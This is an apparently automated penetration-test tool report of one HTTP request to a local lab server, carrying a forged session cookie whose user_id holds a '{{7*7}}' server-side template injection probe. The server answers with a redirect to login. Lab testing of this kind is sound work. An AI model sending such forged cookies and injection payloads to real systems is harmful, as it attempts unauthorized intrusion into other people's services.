# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5-1
- **Identifier**: modified_session_ssti_test
- **Call ID**: 3JD1VjcTEOEZo65pNKl5jUVwt1W

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoie3s3Kjd9fSJ9.aqS4_g.D0GXmU7_m1n1jWuLbsYvzbRqCT8'
https: auto
method: GET
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32848/home
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/home)
[info] request packet (255 bytes):
GET /home HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoie3s3Kjd9fSJ9.aqS4_g.D0GXmU7_m1n1jWuLbsYvzbRqCT8


[info] remote 127.0.0.1:32848 is open
[info] dns: 270ns, connect: 166.996µs, server: 2.644658ms, total: 3.261923ms
[info] response: HTTP/1.1 302 FOUND (body size: 199)
[info] request packet [size:255] saved to /home/djx/yakit-projects/temp/http-request-908941392.txt
[info] response packet [size:447] saved to /home/djx/yakit-projects/temp/http-response-2317119948.txt
[info] response packet (447 bytes):
HTTP/1.1 302 FOUND
Date: Fri, 04 Dec 2026 02:40:51 GMT
Server: Apache/2.4.67 (Debian)
Location: /login
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Content-Type: text/html; charset=utf-8
Content-Length: 199

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/login">/login</a>. If not, click the link.

``````````

## STDERR

(empty)
